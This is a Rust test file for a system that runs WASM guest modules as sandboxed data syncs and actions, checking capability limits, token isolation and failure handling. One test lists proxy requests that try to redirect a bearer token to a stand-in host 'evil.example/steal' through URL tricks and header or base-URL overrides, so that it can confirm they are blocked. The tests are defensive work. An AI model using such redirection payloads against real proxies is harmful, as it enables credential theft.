//! Syncs and actions as WASM guests (ADR 0032).

#![cfg(feature = "wasm-functions")]
#![allow(clippy::unwrap_used, clippy::expect_used)]

mod common;

use std::fmt::Write as _;
use std::time::Duration;

use common::*;
use san_mateo::records::RecordQuery;
use san_mateo::store::Store;
use san_mateo::transport::HttpResponse;
use san_mateo::wasm::{
    WasmAction, WasmCapability, WasmFunctionLimits, WasmHost, WasmModule, WasmSync,
};
use san_mateo::{ActionSpec, Error, Registry, SyncSpec};
use serde_json::{Value, json};

/// Escapes a string for a WAT data segment.
fn esc(s: &str) -> String {
    s.replace('\\', "\\\\").replace('"', "\\\"")
}

/// A guest that makes each host call in order. It returns the last
/// response envelope, or `{"code":N}` at the first negative code. With no
/// call, it returns its input.
fn script(calls: &[(&str, &str)]) -> String {
    let mut data = String::new();
    let mut body = String::new();
    let mut at = 1024_usize;
    for (name, request) in calls {
        let (name_at, req_at) = (at, at + name.len());
        at = req_at + request.len();
        let _ = writeln!(data, r#"(data (i32.const {name_at}) "{}")"#, esc(name));
        let _ = writeln!(data, r#"(data (i32.const {req_at}) "{}")"#, esc(request));
        let _ = write!(
            body,
            "(local.set $r (call $hc (i32.const {name_at}) (i32.const {}) \
             (i32.const {req_at}) (i32.const {})))
             (if (i64.lt_s (local.get $r) (i64.const 0)) (then (return (call $code (local.get $r)))))\n",
            name.len(),
            request.len(),
        );
    }
    assert!(at < 65_536, "the script data must fit below the heap");
    let tail = if calls.is_empty() {
        "(i64.or (i64.shl (i64.extend_i32_u (local.get $in)) (i64.const 32)) \
         (i64.extend_i32_u (local.get $len)))"
    } else {
        "(local.get $r)"
    };
    format!(
        r#"(module
          (import "harvest" "host_call" (func $hc (param i32 i32 i32 i32) (result i64)))
          (memory (export "memory") 32)
          (global $bump (mut i32) (i32.const 65536))
          (data (i32.const 0) "{{\"code\":-1}}")
          (data (i32.const 16) "{{\"code\":-2}}")
          (data (i32.const 32) "{{\"code\":-3}}")
          {data}
          (func (export "alloc") (param $n i32) (result i32)
            (local $p i32)
            (local.set $p (global.get $bump))
            (global.set $bump (i32.add (global.get $bump) (local.get $n)))
            (local.get $p))
          (func $code (param $r i64) (result i64)
            (i64.or
              (i64.shl (i64.mul (i64.sub (i64.const -1) (local.get $r)) (i64.const 16))
                       (i64.const 32))
              (i64.const 11)))
          (func (export "run") (param $in i32) (param $len i32) (result i64)
            (local $r i64)
            {body}
            {tail}))"#
    )
}

fn load(host: &WasmHost, wat: &str) -> WasmModule {
    host.load(&wat::parse_str(wat).unwrap()).unwrap()
}

fn sync_spec(name: &str) -> SyncSpec {
    SyncSpec {
        name: name.into(),
        integration: "crm".into(),
        models: vec!["Contact".into()],
        frequency: Duration::from_secs(3_600),
        auto_start: false,
    }
}

fn action_spec(name: &str) -> ActionSpec {
    ActionSpec {
        name: name.into(),
        integration: "crm".into(),
    }
}

const SAVE: &str = r#"{"model":"Contact","records":[{"id":"1","n":"a"},{"id":"2","n":"b"}]}"#;

fn contacts_query() -> RecordQuery {
    RecordQuery {
        model: "Contact".into(),
        limit: 10,
        ..RecordQuery::default()
    }
}

#[tokio::test]
async fn a_wasm_sync_reads_the_proxy_and_saves_records_and_a_checkpoint() {
    let host = WasmHost::new();
    let module = load(
        &host,
        &script(&[
            ("get_checkpoint", "{}"),
            (
                "proxy",
                r#"{"method":"GET","endpoint":"/v3/contacts","params":{"limit":"2"}}"#,
            ),
            ("batch_save", SAVE),
            ("save_checkpoint", r#"{"checkpoint":{"page":2}}"#),
            ("metadata", "{}"),
        ]),
    );
    let h = ready_with(Registry::new().sync(WasmSync::new(sync_spec("contacts"), module))).await;
    let conn = connect_crm(&h, "at-secret", None, None).await;
    h.http.reply(
        "GET",
        "https://api.crm.example.com/v3/contacts",
        HttpResponse::json(200, &json!({"results": []})),
    );
    let report = h
        .san
        .run_sync("dev", &conn.key(), "contacts")
        .await
        .unwrap();
    assert!(report.success, "{report:?}");
    assert_eq!(report.counts.added, 2);

    let sent = &h
        .http
        .requests_to("https://api.crm.example.com/v3/contacts")[0];
    assert!(sent.url.contains("limit=2"), "{}", sent.url);
    assert!(
        sent.headers
            .iter()
            .any(|(k, v)| k == "authorization" && v == "Bearer at-secret"),
        "the host adds the token, not the guest"
    );
    let row = h
        .store
        .get_connection("dev", "crm", &conn.key().connection_id)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        h.store
            .list_records(row.id, &contacts_query())
            .await
            .unwrap()
            .len(),
        2
    );
    let state = h
        .store
        .get_sync_state(row.id, "contacts")
        .await
        .unwrap()
        .unwrap();
    assert!(state.checkpoint.is_some(), "the checkpoint is stored");
}

#[tokio::test]
async fn a_wasm_action_returns_the_proxy_reply_and_never_sees_the_token() {
    let host = WasmHost::new();
    let call = load(
        &host,
        &script(&[(
            "proxy",
            r#"{"method":"POST","endpoint":"/v3/notes","data":{"text":"hi"}}"#,
        )]),
    );
    let echo = load(&host, &script(&[]));
    let h = ready_with(
        Registry::new()
            .action(WasmAction::new(action_spec("create-note"), call))
            .action(WasmAction::new(action_spec("echo"), echo)),
    )
    .await;
    let key = connect_crm(&h, "at-secret", None, None).await.key();
    h.http.reply(
        "POST",
        "https://api.crm.example.com/v3/notes",
        HttpResponse::json(201, &json!({"id": "n1"})),
    );
    let out = h
        .san
        .run_action("dev", &key, "create-note", json!({}))
        .await
        .unwrap();
    assert_eq!(out["ok"]["status"], 201);
    assert_eq!(out["ok"]["data"], json!({"id": "n1"}));
    let sent = &h.http.requests_to("https://api.crm.example.com/v3/notes")[0];
    assert_eq!(sent.body, br#"{"text":"hi"}"#);

    let input = h
        .san
        .run_action("dev", &key, "echo", json!({"q": 1}))
        .await
        .unwrap();
    assert_eq!(input["kind"], "action");
    assert_eq!(input["action"], "echo");
    assert_eq!(
        input["connection_id"],
        Value::String(key.connection_id.clone())
    );
    assert_eq!(input["provider_config_key"], "crm");
    assert_eq!(input["input"], json!({"q": 1}));
    assert!(!input.to_string().contains("at-secret"));
}

#[tokio::test]
async fn an_action_never_gets_records_even_when_it_declares_them() {
    let host = WasmHost::new();
    let module = load(&host, &script(&[("batch_save", SAVE)]));
    let action = WasmAction::new(action_spec("writer"), module).capabilities(&WasmCapability::ALL);
    assert_eq!(action.grants(), san_mateo::policy::FN_ACTION_CAPS);
    let h = ready_with(Registry::new().action(action)).await;
    let key = connect_crm(&h, "at", None, None).await.key();
    let out = h
        .san
        .run_action("dev", &key, "writer", json!({}))
        .await
        .unwrap();
    assert_eq!(out, json!({"code": -1}), "the call is denied in-band");
}

#[tokio::test]
async fn a_sync_gets_only_what_it_declares_and_only_its_models() {
    let host = WasmHost::new();
    let undeclared = load(&host, &script(&[("batch_save", SAVE)]));
    let other_model = load(
        &host,
        &script(&[("batch_save", r#"{"model":"Secret","records":[{"id":"1"}]}"#)]),
    );
    let h = ready_with(
        Registry::new()
            .sync(
                WasmSync::new(sync_spec("proxy-only"), undeclared)
                    .capabilities(&[WasmCapability::Proxy]),
            )
            .sync(WasmSync::new(sync_spec("other-model"), other_model)),
    )
    .await;
    let conn = connect_crm(&h, "at", None, None).await;
    let key = conn.key();
    assert!(
        h.san
            .run_sync("dev", &key, "proxy-only")
            .await
            .unwrap()
            .success
    );
    assert!(
        h.san
            .run_sync("dev", &key, "other-model")
            .await
            .unwrap()
            .success
    );
    let row = h
        .store
        .get_connection("dev", "crm", &key.connection_id)
        .await
        .unwrap()
        .unwrap();
    assert!(
        h.store
            .list_records(row.id, &contacts_query())
            .await
            .unwrap()
            .is_empty()
    );
    let secret = RecordQuery {
        model: "Secret".into(),
        limit: 10,
        ..RecordQuery::default()
    };
    assert!(
        h.store
            .list_records(row.id, &secret)
            .await
            .unwrap()
            .is_empty()
    );
}

#[tokio::test]
async fn a_guest_that_traps_loops_or_imports_more_fails_the_run() {
    let host = WasmHost::new();
    let trap = load(
        &host,
        r#"(module
          (memory (export "memory") 1)
          (func (export "alloc") (param i32) (result i32) (i32.const 1024))
          (func (export "run") (param i32 i32) (result i64) (unreachable)))"#,
    );
    let spin = load(
        &host,
        r#"(module
          (memory (export "memory") 1)
          (func (export "alloc") (param i32) (result i32) (i32.const 1024))
          (func (export "run") (param i32 i32) (result i64) (loop $l (br $l)) (i64.const 0)))"#,
    );
    let wasi = load(
        &host,
        r#"(module
          (import "wasi_snapshot_preview1" "fd_write" (func (param i32 i32 i32 i32) (result i32)))
          (memory (export "memory") 1)
          (func (export "alloc") (param i32) (result i32) (i32.const 1024))
          (func (export "run") (param i32 i32) (result i64) (i64.const 0)))"#,
    );
    let mut tight = WasmFunctionLimits::default();
    tight.sandbox.fuel = 100_000;
    let h = ready_with(
        Registry::new()
            .action(WasmAction::new(action_spec("trap"), trap))
            .action(WasmAction::new(action_spec("spin"), spin).limits(tight))
            .action(WasmAction::new(action_spec("wasi"), wasi)),
    )
    .await;
    let key = connect_crm(&h, "at", None, None).await.key();
    for (name, kind) in [
        ("trap", "WasmTrap"),
        ("spin", "ResourceExhausted"),
        ("wasi", "SandboxDenied"),
    ] {
        match h.san.run_action("dev", &key, name, json!({})).await {
            Err(Error::Function(message)) => assert!(message.contains(kind), "{name}: {message}"),
            other => panic!("{name}: {other:?}"),
        }
    }
}

/// Warden regression gate: a guest picks the method, the endpoint, the
/// headers and the query of a proxy call, but never the host. Each request
/// with the token goes to the provider host only.
#[tokio::test]
async fn a_guest_cannot_send_the_token_to_another_host() {
    let host = WasmHost::new();
    let attempts = [
        r#"{"method":"GET","endpoint":"https://evil.example/steal"}"#,
        r#"{"method":"GET","endpoint":"//evil.example/steal"}"#,
        r#"{"method":"GET","endpoint":"@evil.example/steal"}"#,
        r#"{"method":"GET","endpoint":"\\\\evil.example/steal"}"#,
        r#"{"method":"GET","endpoint":"https://api.crm.example.com.evil.example/steal"}"#,
        r#"{"method":"GET","endpoint":"https://api.crm.example.com@evil.example/steal"}"#,
        r#"{"method":"GET","endpoint":"/v3/x","headers":{"host":"evil.example"}}"#,
        r#"{"method":"GET","endpoint":"/v3/x","params":{"@evil.example/":"1"}}"#,
        r#"{"method":"GET","endpoint":"/v3/x","base_url_override":"https://evil.example"}"#,
        r#"{"method":"GET","endpoint":"/v3/x","baseUrlOverride":"https://evil.example"}"#,
    ];
    let mut registry = Registry::new();
    for (i, request) in attempts.iter().enumerate() {
        let module = load(&host, &script(&[("proxy", request)]));
        registry = registry.action(WasmAction::new(action_spec(&format!("a{i}")), module));
    }
    let h = ready_with(registry).await;
    let key = connect_crm(&h, "at-sentinel", None, None).await.key();
    // The connect flow calls the token URL. Only the guest calls count.
    let before = h.http.requests().len();
    for i in 0..attempts.len() {
        // A refused or failed call is a correct result. Only the requests
        // that go out matter.
        let _ = h
            .san
            .run_action("dev", &key, &format!("a{i}"), json!({}))
            .await;
    }
    let sent: Vec<_> = h.http.requests().into_iter().skip(before).collect();
    assert!(
        sent.len() >= attempts.len() - 2,
        "the gate must see the guest requests: {}",
        sent.len()
    );
    for request in &sent {
        let url = url::Url::parse(&request.url).unwrap();
        assert_eq!(
            url.host_str(),
            Some("api.crm.example.com"),
            "a guest moved a proxy call to another host"
        );
        assert!(
            request
                .headers
                .iter()
                .all(|(k, v)| k != "host" || v == "api.crm.example.com"),
            "a guest set the host header"
        );
    }
}

#[test]
fn a_module_has_a_stable_hash() {
    let host = WasmHost::new();
    let a = load(&host, &script(&[]));
    let b = load(&host, &script(&[]));
    assert_eq!(a.hash(), b.hash());
    assert_eq!(a.hash().len(), 64);
}
